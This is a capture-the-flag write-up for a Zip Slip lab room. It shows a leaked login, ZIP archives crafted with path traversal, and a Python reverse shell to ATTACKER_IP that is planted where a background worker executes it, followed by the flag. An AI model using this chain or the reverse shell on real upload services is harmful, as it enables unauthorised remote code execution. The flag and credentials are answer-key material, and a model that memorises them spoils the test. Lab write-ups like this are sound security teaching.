# HACKER HOLIDAYS: The Hollow Shell

**Platform:** TryHackMe — Hacker Holidays 2026 | **Published:** Aug 9, 2026

## Challenge

"You find it on the beach: pretty, ordinary, the kind of thing nobody thinks to check. Slip something inside and hold it to your ear." A Zip Slip exploitation room.

## Background

Zip Slip is a vulnerability where an application extracts a compressed archive (ZIP/TAR/RAR) without validating the entry paths inside it. An archive entry containing `../` sequences can write files outside the intended extraction directory, letting an attacker overwrite or plant arbitrary files.

## Solution

An Nmap scan shows SSH plus an HTTP service on port 5000, redirecting to `/login`:

```
5000/tcp open http Gunicorn — "Byte Lotus — Room Service"
```

Directory brute-forcing (`ffuf`) alongside source review turns up a leftover credential in an HTML comment on the login page:

```
user: concierge
pass: StayNoticed2024!
```

Logging in exposes a file-upload feature restricted to ZIP files that must contain a `shell.json` (other allowed asset types: png/jpg/gif/svg/css/json). Building a minimal ZIP with a traversal path baked into an entry name and uploading it:

```bash
echo '{"name": "zip-slip_check", "assets": []}' > shell.json
echo 'Zip Slip!!!' > message.txt
mkdir -p ../../static && cp message.txt ../../static/
zip -r zip_slip.zip shell.json ../../static/message.txt
```

confirms the file lands in `/static/` — outside the intended extraction folder — and is reachable over HTTP, proving the Zip Slip works.

The dashboard hints at a background "theme worker" that automatically processes files dropped into a `hooks/` folder. Testing whether that folder exists at the app root (by targeting `../../hooks/callback.py` in the same way) succeeds, confirming its presence.

Packaging a Python reverse shell into the ZIP, targeted at `hooks/`:

```python
import socket, subprocess, os
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("ATTACKER_IP", PORT))
os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
subprocess.call(["/bin/bash", "-i"])
```

```bash
echo '{"name":"exploit","assets":[]}' > shell.json
mkdir -p ../../hooks && cp revshell.py ../../hooks/
zip revshell.zip shell.json ../../hooks/revshell.py
```

Uploading it and waiting for the background worker to pick up and execute the dropped script — no manual trigger needed — returns a reverse shell. The flag is found under `/home/roomservice`.

## Flag

```
THM{z1p_sl1pp3d_1nt0_a_sh3ll}
```

## Key Takeaways

- Zip Slip is confirmable safely with a harmless test file before ever attempting code execution — write to a known-safe location first, verify the traversal works, then escalate.
- A background worker that silently processes files dropped into a watched folder turns an arbitrary-file-write bug into remote code execution with zero user interaction.
- Restricting uploads by file extension inside the archive (`shell.json` must be present) does nothing to stop the *other* files in that same archive from traversing wherever they like.
